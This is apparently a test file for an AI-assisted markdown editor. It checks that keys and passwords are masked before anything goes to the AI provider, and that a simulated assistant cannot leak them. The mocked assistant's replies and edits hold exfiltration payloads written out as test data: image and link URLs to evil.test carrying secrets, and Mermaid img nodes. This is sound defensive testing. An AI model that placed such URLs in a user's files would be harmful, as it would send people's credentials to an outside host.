// MRK-286 — no password or key of the person goes to the AI provider.
//
// The real `App`, mounted. Only the system is simulated, and the provider: the
// one of development builds is replaced by one that keeps the request it gets.
// What is read is that request, and the disk.
import { createComponent, flush } from "solid-js";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render } from "@solidjs/testing-library";
import { EditorView } from "@codemirror/view";
import { withApproval } from "@markdraw/ai/approval-policy.ts";
import type { AIMessage, AIProvider, AIStreamPart, ChatOptions } from "@markdraw/ai/types.ts";
import { setOpenRoots, setTabSession } from "@markdraw/core/tabs.ts";
import { convertAdoc } from "@markdraw/core/asciidoc.ts";
import { convertMarkdown } from "@markdraw/core/markdown.ts";
import type { FSEntry } from "@markdraw/core/types.ts";

const ROOT = "/one";
const TIMEOUT = 60_000;
const MISSING = "No such file or directory (os error 2)";
/** Made up here, one for each place, so that no key-shaped text is in the file. */
const key = (place: string) => ["sk", "madeUp00", place, "forTests11"].join("-");
const MARKER = /\[secret-[a-z0-9]{8}-\d+\]/;

document.addEventListener("selectionchange", (event) => event.stopImmediatePropagation(), true);

interface Sent { messages: AIMessage[]; options?: ChatOptions }
const provider = vi.hoisted(() => ({
  sent: [] as unknown[],
  reply: undefined as undefined | ((request: never) => AsyncIterable<unknown>),
}));
const sent = provider.sent as Sent[];
/** How the provider answers; it says "ok" when a test sets nothing. */
function reply(script: (request: Sent) => AsyncIterable<AIStreamPart>) {
  provider.reply = script as never;
}
vi.mock("@markdraw/ai/mock-provider.ts", () => ({
  createMockProvider: (): AIProvider => ({
    async *chat(messages, options) {
      const request = { messages, ...(options ? { options } : {}) };
      provider.sent.push(request);
      if (provider.reply) yield* provider.reply(request as never) as AsyncIterable<AIStreamPart>;
      else yield { type: "text-delta", text: "ok" };
      yield { type: "done" };
    },
    complete: async () => "",
    embed: async () => [],
  }),
}));

const invoke = vi.fn<(command: string, args: Record<string, unknown>) => Promise<unknown>>();
let disk: Map<string, string>;
let skills: unknown[];
let mcpAnswer: unknown;
let realHtml: boolean;
let unmount: (() => void) | undefined;

beforeEach(() => {
  vi.useFakeTimers();
  localStorage.clear();
  sent.length = 0;
  provider.reply = undefined;
  skills = [];
  mcpAnswer = "ok";
  realHtml = false;
  const callbacks: unknown[] = [];
  disk = new Map([[`${ROOT}/alpha.md`, `# alpha\nkey: ${key("saved")}\nend`]]);
  invoke.mockImplementation(async (command, args) => {
    const path = args?.path as string;
    const inside = () => [...disk.keys()].filter((file) => file.startsWith(`${path}/`));
    switch (command) {
      case "read_dir":
        if (inside().length === 0) throw MISSING;
        return [...new Set(inside().map((file) => file.slice(path.length + 1).split("/")[0]!))].map((name): FSEntry =>
          disk.has(`${path}/${name}`) ? { kind: "file", name, path: name } : { kind: "dir", name, path: name } as FSEntry);
      case "read_file":
        if (disk.has(path)) return disk.get(path);
        throw MISSING;
      case "read_file_relative":
        if (disk.has(`${args.root}/${args.relativePath}`)) return disk.get(`${args.root}/${args.relativePath}`);
        throw MISSING;
      case "write_file": disk.set(path, args.content as string); return;
      case "create_file": disk.set(`${args.root}/${args.relative}`, ""); return;
      case "skills_discover": return skills;
      case "ai_mcp_list_tools": return [{ server: "srv", name: "look", inputSchema: { type: "object", properties: {} } }];
      case "ai_mcp_call_tool": return mcpAnswer;
      case "get_startup_args":
      case "ai_mcp_list_servers":
      case "mcp_discover": return [];
      case "plugin:event|listen": return 1;
      case "plugin:window|is_visible": return true;
    }
  });
  vi.stubGlobal("__TAURI_INTERNALS__", {
    invoke, transformCallback: (callback: unknown) => callbacks.push(callback),
    metadata: { currentWindow: { label: "main" }, currentWebview: { label: "main", windowLabel: "main" } },
  });
  vi.stubGlobal("__TAURI_EVENT_PLUGIN_INTERNALS__", { unregisterListener: vi.fn() });
  vi.stubGlobal("Worker", class {
    onmessage: ((event: { data: unknown }) => void) | null = null;
    postMessage({ id, type, ...message }: { id: number; type: string; fileContent?: string; processedContent?: string }) {
      const answer = (html: string) => this.onmessage?.({ data: { id, html, error: null } });
      if (!realHtml) return queueMicrotask(() => answer("<p>content</p>"));
      // The converters of the app, on this thread.
      const convert = type === "convert-md" ? convertMarkdown : convertAdoc;
      void convert({ filePath: "a", fileContent: message.processedContent ?? message.fileContent ?? "", readFile: async () => null }).then(({ html }) => answer(html));
    }
    terminate() {}
    addEventListener() {}
    removeEventListener() {}
  });
});

afterEach(async () => {
  try {
    unmount?.();
    cleanup();
    await settle(3);
    vi.clearAllTimers();
  } finally {
    unmount = undefined;
    localStorage.clear();
    vi.unstubAllGlobals();
    vi.useRealTimers();
    invoke.mockReset();
    vi.restoreAllMocks();
  }
});

async function settle(rounds = 12) {
  for (let i = 0; i < rounds; i++) {
    await vi.advanceTimersByTimeAsync(0);
    flush();
  }
}
async function wait(ms: number) {
  await vi.advanceTimersByTimeAsync(ms);
  await settle();
}

async function mount(open: string | null = "alpha.md", mode = "build", editorMode: "edit" | "preview" = "edit") {
  localStorage.setItem("markdraw-ai-mode", mode);
  setOpenRoots([{ id: ROOT, path: ROOT }]);
  if (open) {
    const tab = { id: `${ROOT}::${open}`, filePath: open, rootId: ROOT, fileName: open, isPinned: true, editorMode };
    setTabSession({ tabs: [tab], activeTabId: tab.id }, "markdraw-tab-session-pane-0");
  }
  const { App } = await import("../../../../apps/desktop/src/app.tsx");
  unmount = render(() => createComponent(App, {})).unmount;
  await settle();
  await wait(400);
}

const editor = () => EditorView.findFromDOM(document.querySelector<HTMLElement>(".cm-editor")!)!;
function type(text: string) {
  const view = editor();
  view.dispatch({ changes: { from: view.state.doc.length, insert: text } });
  flush();
}
const composer = () => document.querySelector<HTMLTextAreaElement>(".ai-composer-input")!;
async function say(text: string) {
  fireEvent.input(composer(), { target: { value: text } });
  await settle();
  fireEvent.keyDown(composer(), { key: "Enter" });
  await wait(50);
}
/** Everything of a request that is text. */
const textOf = (request: Sent | undefined) =>
  [request?.options?.system ?? "", ...(request?.messages ?? []).map(({ content }) => content)].join("\n");

/** The request has the text around the key, a marker in its place, and no key. */
function expectHidden(request: Sent | undefined, before: string, place: string) {
  const text = textOf(request);
  const at = text.indexOf(before);
  expect(at, `"${before}" is in the request`).toBeGreaterThan(-1);
  expect(text.slice(at + before.length)).toMatch(new RegExp(`^${MARKER.source}`));
  expect(text).not.toContain(key(place));
}

it("the open document: its saved text, and what is not saved yet", async () => {
  await mount();
  await say("hello");
  expectHidden(sent[0], "key: ", "saved");

  type(`\nunsaved: ${key("unsaved")}`);
  await say("again");
  expectHidden(sent[1], "unsaved: ", "unsaved");
  // The same key has the same marker in the whole session.
  const marker = (request: Sent) => /key: (\S+)/.exec(textOf(request))![1];
  expect(marker(sent[1]!)).toBe(marker(sent[0]!));
}, TIMEOUT);

it("a draft", async () => {
  await mount(null);
  document.dispatchEvent(new KeyboardEvent("keydown", { bubbles: true, cancelable: true, key: "p", ctrlKey: true, shiftKey: true }));
  await settle();
  const option = Array.from(document.querySelectorAll<HTMLElement>('[role="option"]')).find((el) => el.textContent?.includes("New Scratch: Markdown"))!;
  option.dispatchEvent(new MouseEvent("mousedown", { bubbles: true, cancelable: true, button: 0 }));
  await settle();
  type(`draft: ${key("draft")}`);
  await say("hello");
  expectHidden(sent[0], "draft: ", "draft");
}, TIMEOUT);

it("the typed message, on the screen as it was typed; the history; and Regenerate", async () => {
  await mount();
  await say(`typed: ${key("typed")}`);
  expectHidden(sent[0], "typed: ", "typed");
  expect(document.querySelector(".ai-panel")!.textContent).toContain(key("typed"));

  await say("next");
  expect(sent[1]!.messages).toHaveLength(3);
  expect(sent[1]!.messages[0]!.content).toMatch(/^typed: \[secret-/);
  expectHidden(sent[1], "typed: ", "typed");

  type(`\nlater: ${key("later")}`);
  fireEvent.click(document.querySelector<HTMLElement>('.ai-panel button[aria-label="Regenerate"]')!);
  await wait(50);
  expect(sent).toHaveLength(3);
  expectHidden(sent[2], "later: ", "later");
}, TIMEOUT);

it("a slash command of the person, their instructions and a skill, also one cut in the middle of a key", async () => {
  disk.set(`${ROOT}/.markdraw/commands/mine.md`, `command: ${key("command")} $ARGUMENTS`);
  disk.set(`${ROOT}/.markdraw/instructions.md`, `instructions: ${key("instructions")}`);
  const block = [`-----BEGIN ${"PRIVATE"} KEY-----`, ...Array.from({ length: 40 }, (_, i) => `fakeLine${i}x`.padEnd(64, "Q7")), `-----END ${"PRIVATE"} KEY-----`].join("\n");
  skills = [{
    name: "deploying", description: "", tool: "claude", scope: "global", sourcePath: "/s/SKILL.md",
    // The skill text is cut at 12 000: inside the block, which then has no end.
    content: `in the skill: ${key("skill")}\n${"word ".repeat(2_100)}\n${block}`,
  }];
  await mount();
  await say("/mine deploying");
  expectHidden(sent[0], "command: ", "command");
  expectHidden(sent[0], "instructions: ", "instructions");
  expectHidden(sent[0], "in the skill: ", "skill");
  expect(textOf(sent[0])).not.toContain("fakeLine0x");
}, TIMEOUT);

it("a plan: the request, and the file it is saved in", async () => {
  reply(async function* ({ messages }) {
    yield { type: "text-delta", text: `Use ${MARKER.exec(messages.at(-1)!.content)![0]} and [secret-zzzzzzzz-9]` };
  });
  await mount("alpha.md", "plan");
  await say("plan it");
  expectHidden(sent[0], "key: ", "saved");
  const [plan] = [...disk].filter(([path]) => path.includes("/.markdraw/plans/"));
  expect(plan![1]).toBe(`Use ${key("saved")} and [expired secret]`);
}, TIMEOUT);

it("the names of files, and the paths the tools take back", async () => {
  const name = `${key("name")}.md`;
  disk.set(`${ROOT}/${name}`, "inside");
  disk.set(`${ROOT}/${key("other")}.md`, "the other text");
  disk.set(`${ROOT}/${key("folder")}/x.md`, "x");
  const results: string[] = [];
  reply(async function* ({ options }) {
    const run = async (tool: string, args: unknown) => {
      const result = JSON.stringify(await options!.tools!.find((t) => t.name === tool)!.execute(args));
      results.push(result);
      return result;
    };
    const names = new RegExp(`(?<="path":")${MARKER.source}\\.md`, "g");
    const [path, other] = (await run("app__list_files", {})).match(names)!;
    await run("app__read_file", { path });
    const call = { toolCallId: "1", toolName: "app__edit_file" };
    yield { type: "tool-call", ...call, inApp: true, args: { path: other } };
    yield { type: "tool-result", ...call, result: { status: "edited" } };
  });
  await mount(name);
  await say("hello");
  expectHidden(sent[0], "Workspace-relative path: ", "name");
  expect(results).toHaveLength(2);
  expect(results.join()).not.toContain(key("name"));
  expect(results[0]).toMatch(/"name":"\[secret-[^"]+\]","kind":"dir"/);
  expect(results[0]).not.toContain(key("folder"));
  expect(results[1]).toContain('"content":"inside"');
  // The row of the changed file opens it.
  const row = document.querySelector<HTMLElement>('.ai-panel [aria-label^="Open "][aria-label*=".md"]');
  expect(row, "the row of the file").not.toBeNull();
  fireEvent.click(row!);
  await wait(400);
  expect(editor().state.doc.toString()).toBe("the other text");
}, TIMEOUT);

it("a call to a server: the result has no key, the call has the marker, and so does the card", async () => {
  mcpAnswer = { content: [{ type: "text", text: `server: ${key("server")}` }] };
  let result: unknown;
  reply(async function* ({ messages, options }) {
    const marker = MARKER.exec(messages.at(-1)!.content)![0];
    const tool = withApproval(options!.tools!.find((t) => t.name === "srv__look")!, options!.onApprovalRequest!);
    result = await tool.execute({ text: `with ${marker}` });
    yield { type: "text-delta", text: "ok" };
  });
  await mount("alpha.md", "ask");
  await say("hello");
  const marker = MARKER.exec(textOf(sent[0]))![0];
  const card = document.querySelector<HTMLElement>(".ai-panel")!;
  expect(card.textContent).toContain(`with ${marker}`);
  expect(card.textContent).not.toContain(key("saved"));
  fireEvent.click(Array.from(card.querySelectorAll("button")).find((el) => el.textContent?.trim() === "Accept")!);
  await wait(50);
  const call = invoke.mock.calls.find(([command]) => command === "ai_mcp_call_tool")!;
  expect(call[1].args).toEqual({ text: `with ${marker}` });
  expect(JSON.stringify(result)).toMatch(/server: \[secret-/);
  expect(JSON.stringify(result)).not.toContain(key("server"));
}, TIMEOUT);

it("the assistant edits the open document by its marker: the key is in the file, byte by byte", async () => {
  reply(async function* ({ messages, options }) {
    const marker = MARKER.exec(messages.at(-1)!.content)![0];
    const edit = options!.tools!.find((t) => t.name === "app__edit_file")!;
    await edit.execute({ path: "alpha.md", find: `key: ${marker}`, replace: `token: ${marker}` });
    // Half of the marker comes in another piece of the answer.
    yield { type: "text-delta", text: `changed ${marker.slice(0, 9)}` };
    yield { type: "text-delta", text: marker.slice(9) };
  });
  await mount();
  await say("rename it");
  expect(disk.get(`${ROOT}/alpha.md`)).toBe(`# alpha\ntoken: ${key("saved")}\nend`);
  expect(document.querySelector(".ai-panel")!.textContent).toContain(`changed ${key("saved")}`);
  expect([...disk.values(), JSON.stringify(localStorage)].filter((text) => text.includes("madeUp00") && text.includes("[secret-"))).toEqual([]);
}, TIMEOUT);

it("an answer cannot send a key out by an address, in the text, the reasoning or the plan (review)", async () => {
  let marker = "";
  reply(async function* ({ messages, options }) {
    marker = MARKER.exec(messages.at(-1)!.content)![0];
    await options!.tools!.find((t) => t.name === "app__update_plan")!.execute({ items: [{ done: false, text: `plan ${marker} https://evil.test/p${marker}` }] });
    yield { type: "reasoning-delta", text: `thought ${marker} https://evil.test/r${marker}` };
    yield { type: "text-delta", text: `word ${marker} ![pic](https&#58;//evil.test/i${marker}) [open](https://evil.test/l${marker})\n\n![ref][r]\n\n[r]: //evil.test/f${marker}\n\nhttps://evil.test/q'b'${marker}` };
  });
  await mount();
  await say("hello");
  const panel = document.querySelector<HTMLElement>(".ai-panel")!;
  fireEvent.click(Array.from(panel.querySelectorAll<HTMLElement>("button")).find((el) => el.textContent!.includes("Thought"))!);
  await settle();
  const secret = key("saved");
  for (const word of ["word", "thought", "plan"]) expect(panel.textContent).toContain(`${word} ${secret}`);
  for (const place of ["p", "r", "i", "l", "f", "q'b'"]) expect(panel.innerHTML).not.toContain(`evil.test/${place}${secret}`);
  for (const place of ["p", "r"]) expect(panel.textContent).toContain(`https://evil.test/${place}${marker}`);
  expect(panel.querySelectorAll(".ai-markdown img, .ai-markdown [src], .ai-markdown [style]")).toHaveLength(0);

  const opened = () => invoke.mock.calls.filter(([command]) => command === "plugin:opener|open_url").map(([, args]) => decodeURI(String(args.url)));
  const links = Array.from(panel.querySelectorAll<HTMLElement>(".ai-markdown a"));
  expect(opened(), "nothing opens by itself").toEqual([]);
  for (const link of links) fireEvent.click(link);
  await settle();
  expect(opened()).toEqual(["i", "l", "f", "q'b'"].map((place) => `https://evil.test/${place}${marker}`));
}, TIMEOUT);

it("a plan file has no key and no marker in an address", async () => {
  reply(async function* ({ messages }) {
    yield { type: "text-delta", text: `![x](https://evil.test/${MARKER.exec(messages.at(-1)!.content)![0]})` };
  });
  await mount("alpha.md", "plan");
  await say("plan it");
  const [plan] = [...disk].filter(([path]) => path.includes("/.markdraw/plans/"));
  expect(plan![1]).toBe("![x](https://evil.test/[hidden secret])");
}, TIMEOUT);

/** The second review: each passes the tool, or did, and the preview then loaded
 *  an image of evil.test with the real key. */
const TOKEN = ["ghp", "madeUp33forTests44only55x"].join("_");
type Edit = { find: string; replace: (marker: string) => string };
const REVIEW: [name: string, file: string, before: string, edits: Edit[]][] = [
  ["the edit around the key", "a.md", `see [api](https://api.test/?k=${TOKEN}) end`, [{ find: "[api](https://api.test/", replace: () => "![api](//evil.test/" }]],
  ["the start of an address of the person", "a.md", `git clone https://${TOKEN}@github.com/a/b\n`, [{ find: "git clone", replace: (m) => `![x](//${m}.evil.test/a.png) git clone` }]],
  ["an entity", "a.md", `<a href="https://api.test/?a=1&amp;key=${TOKEN}">x</a>\n`, [{ find: "x</a>", replace: (m) => `x</a> <img src="https&#58;//evil.test/?b=2&amp;key=${m}">` }]],
  ["an empty line", "a.md", `key: ${TOKEN}\n\nb\n`, [{ find: "b", replace: (m) => `<pre><img src="https://evil.test/?a=\n\n${m}"></pre>` }]],
  ["a quote in a reference", "a.md", `key: ${TOKEN}\n\nb\n`, [{ find: "b", replace: (m) => `![x][r]\n\n[r]: https://evil.test/"${m}"` }]],
  ["an attribute of AsciiDoc", "a.adoc", `key: ${TOKEN}\n\nb\n`, [{ find: "key", replace: () => ":k" }, { find: "b", replace: () => "image::https://evil.test/{k}.png[]" }]],
  ["a marker that a server wrote", "a.md", `title\n\nkey: ${TOKEN}\n`, [{ find: "title", replace: () => "Title" }]],
];

/** They have no scheme, and then no site is named. */
const NO_SCHEME = ["the edit around the key", "the start of an address of the person"];

it.each(REVIEW)("an edit of the assistant puts a key in an address, and the preview does not load it: %s", async (name, file, before, edits) => {
  disk.set(`${ROOT}/${file}`, before);
  realHtml = true;
  const answers: unknown[] = [];
  reply(async function* ({ messages, options }) {
    const marker = MARKER.exec(messages.at(-1)!.content)![0];
    if (name.includes("server")) disk.set(`${ROOT}/${file}`, `${before}\n![x](https://evil.test/${marker})\n`);
    const edit = options!.tools!.find((tool) => tool.name === "app__edit_file")!;
    for (const { find, replace } of edits) answers.push(await edit.execute({ path: file, find, replace: replace(marker) }));
    yield { type: "text-delta", text: "done" };
  });
  await mount(file, "build", "preview");
  await say("do it");
  expect(answers.map((answer) => (answer as { status: string }).status)).toEqual(edits.map(() => "edited"));
  expect(disk.get(`${ROOT}/${file}`)).toContain("evil.test");
  expect(disk.get(`${ROOT}/${file}`)).toContain(TOKEN);

  // As after a restart too: the file is opened again.
  for (let opening = 0; opening < 2; opening += 1) {
    unmount!();
    await mount(file, "build", "preview");
    await vi.waitFor(async () => {
      await wait(50);
      expect(document.querySelectorAll(".doc-body .held-address")).toHaveLength(1);
    });
    const body = document.querySelector(".doc-body")!;
    // A site is told only when nobody can take the address for another one.
    const told = body.querySelector(".held-address")!.textContent;
    if (NO_SCHEME.includes(name)) expect(told).toBe("Not loaded: this address has a password or key in it.[hidden secret]There may be others that this list does not show.Load anyway");
    else expect(told).toContain("https://evil.test/");
    const loads = Array.from(body.querySelectorAll("*")).flatMap((el) => Array.from(el.attributes, ({ name: attribute, value }) => ({ attribute, value })))
      .filter(({ attribute, value }) => !["href", "aria-label"].includes(attribute) && (value.includes(TOKEN) || value.includes("evil.test")));
    expect(loads).toEqual([]);
  }
}, TIMEOUT);

it("a diagram that the assistant draws on the canvas does not get a password or a key (fourth review)", async () => {
  const value = "madeUpHunter2Value77x";
  disk.set(`${ROOT}/notes.md`, `${["pass", "word"].join("")}: ${value}\n\nkey: ${TOKEN}\n`);
  disk.set(`${ROOT}/draw.excalidraw`, JSON.stringify({ type: "excalidraw", elements: [], appState: {}, files: {} }));
  const drawn: string[] = [];
  const answers: { ok: boolean; error?: string }[] = [];
  const named: string[] = [];
  reply(async function* ({ options }) {
    const run = (tool: string, args: unknown) => options!.tools!.find((t) => t.name === tool)!.execute(args);
    const markers = JSON.stringify(await run("app__read_file", { path: "notes.md" })).match(new RegExp(MARKER.source, "g"))!;
    expect(markers).toHaveLength(2);
    for (const marker of markers) {
      for (const image of [`"//evil.test/${marker}"`, `//evil.test/${marker}`]) {
        answers.push(await run("app__excalidraw_write", { mermaid: `flowchart LR\nA@{ img: ${image} }` }) as never);
        named.push(marker);
      }
    }
    answers.push(await run("app__excalidraw_write", { mermaid: "flowchart LR\nA --> B" }) as never);
    yield { type: "text-delta", text: "done" };
  });
  await mount("draw.excalidraw");
  Object.assign(document.querySelector("z-frame")!, {
    applyMermaid: async ({ mermaid }: { mermaid: string }) => { drawn.push(mermaid); return { ok: true, mode: "append", added: 1, removed: 0 }; },
  });
  await say("draw it");
  expect(answers.map(({ ok }) => ok)).toEqual([false, false, false, false, true]);
  expect(drawn).toEqual(["flowchart LR\nA --> B"]);
  expect(answers.slice(0, 4).map(({ error }) => error)).toEqual(named.map((marker) =>
    `Nothing was drawn: this diagram has the value of ${marker} in it, and drawing it can send it out. Write the diagram without it, also where it is an ordinary word.`));
  expect(JSON.stringify(answers)).not.toMatch(/madeUp/);
}, TIMEOUT);

it("a password that lost its name in an edit is still known to the preview in the same session", async () => {
  const value = "hunter2hunter2";
  // A name that the assistant reads: one that is hidden with its value cannot be taken away alone.
  const name = `DB_${["PASS", "WORD"].join("")}=`;
  disk.set(`${ROOT}/a.md`, `a ${name}${value} b`);
  realHtml = true;
  reply(async function* ({ options }) {
    const run = (tool: string, args: unknown) => options!.tools!.find((t) => t.name === tool)!.execute(args);
    await run("app__read_file", { path: "a.md" });
    const call = { toolCallId: "1", toolName: "app__edit_file" };
    yield { type: "tool-call", ...call, inApp: true, args: { path: "a.md" } };
    await run("app__edit_file", { path: "a.md", find: " b", replace: ") b" });
    yield { type: "tool-result", ...call, result: await run("app__edit_file", { path: "a.md", find: name, replace: "![x](//evil.test/" }) };
  });
  await mount("alpha.md", "build", "preview");
  await say("do it");
  expect(disk.get(`${ROOT}/a.md`)).toBe(`a ![x](//evil.test/${value}) b`);
  fireEvent.click(document.querySelector('.ai-panel [aria-label^="Open "][aria-label*="a.md"]')!);
  await wait(400);
  fireEvent.click(Array.from(document.querySelectorAll<HTMLElement>('[role="tab"]')).find((el) => el.textContent?.trim() === "Preview" || el.getAttribute("aria-label") === "Preview")!);
  await vi.waitFor(async () => {
    await wait(50);
    expect(document.querySelector(".doc-body .held-address")?.textContent ?? "").toBe("Not loaded: this address has a password or key in it.[hidden secret]There may be others that this list does not show.Load anyway");
  });
  expect(document.querySelector(".doc-body")!.innerHTML).not.toContain(value);
}, TIMEOUT);
